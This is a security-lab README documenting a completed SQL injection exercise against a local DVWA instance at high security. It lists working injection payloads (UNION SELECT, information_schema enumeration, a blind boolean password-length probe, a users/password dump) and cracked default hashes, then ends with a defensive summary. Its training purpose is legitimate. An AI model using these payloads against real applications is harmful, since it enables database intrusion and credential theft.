# Part C: DVWA SQL Injection (High Security)

This directory documents Part C (DVWA SQL Injection at High security) executed live against a local DVWA instance (`http://localhost:8080`, `vulnerables/web-dvwa`).

## Completion Status

**[STATUS: COMPLETED]**

- Task: Executed Stages 1 through 8 of the DVWA High-security SQL Injection exercise (source inspection, injectability probes, column-count determination, back-end identification, schema enumeration, blind boolean extraction, UNION-based credential extraction, and offline hash cracking).
- Summary of findings:
  - **Stage 1:** High security stores the submitted ID in `$_SESSION['id']` via `session-input.php` and interpolates it into `SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;`.
  - **Stage 2:** `1'` broke the query (`Something went wrong.`), while `1''` recovered the normal `admin` record.
  - **Stage 3:** `ORDER BY 4-- -` failed and `ORDER BY 2-- -` succeeded, confirming 2 columns.
  - **Stage 4:** `1' UNION SELECT @@version, database()-- -` returned `10.1.26-MariaDB-0+deb9u1` and `dvwa`.
  - **Stage 5:** `information_schema` enumeration listed tables `guestbook` and `users`, and all 8 columns of `users`.
  - **Stage 6:** Blind boolean probe `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin')=32-- -` returned TRUE.
  - **Stage 7:** `1' UNION SELECT user, password FROM users-- -` dumped all 5 user rows (`admin`, `gordonb`, `1337`, `pablo`, `smithy`).
  - **Stage 8:** CrackStation.net cracked `admin` (`5f4dcc3b5aa765d61d8327deb882cf99` -> `password`) and `gordonb` (`e99a18c428cb38d5f260853678922e03` -> `abc123`).
- Captured evidence (`../screenshots/part-c/`):
  - `01-stage1-security-high.png` — DVWA Security set to High
  - `02-stage1-session-input-popup.png` — High-security `session-input.php` popup
  - `03-stage1-view-source.png` — `vulnerables/sqli/source/high.php` View Source
  - `04-stage2-quote-error.png` — Stage 2 `1'` error response
  - `05-stage2-quote-reclosed.png` — Stage 2 `1''` recovered response
  - `06-stage3-order-by-4.png` — Stage 3 `ORDER BY 4-- -` error response
  - `07-stage3-order-by-2.png` — Stage 3 `ORDER BY 2-- -` valid response
  - `08-stage4-version-database.png` — Stage 4 DBMS version and database name
  - `09-stage5-tables-enum.png` — Stage 5 `information_schema.tables` output
  - `10-stage5-columns-enum.png` — Stage 5 `information_schema.columns` output
  - `11-stage6-blind-boolean.png` — Stage 6 blind boolean `LENGTH(password)=32` TRUE response
  - `12-stage7-union-users-dump.png` — Stage 7 UNION-based `users` table dump
  - `13-stage8-crackstation-input.png` — Stage 8 CrackStation submission
  - `14-stage8-crackstation-results.png` — Stage 8 CrackStation results (`cracked: 2`)

## Lab Scope Reminder

All practical exercises in Part C must be performed exclusively against a locally hosted DVWA instance on an isolated machine. Do not test against external or production systems.

## Defensive Summary

SQL injection occurs when untrusted input is concatenated into a SQL statement instead of being bound as data. Moving input between GET parameters, POST bodies, and PHP session variables changes how a request is delivered, but it does not eliminate injection if the query still interpolates the value. Using parameterized queries (prepared statements) separates SQL syntax from data values, and replacing unsalted MD5 password hashes with a salted adaptive algorithm such as Argon2id or bcrypt protects stored credentials even if a database table is disclosed.
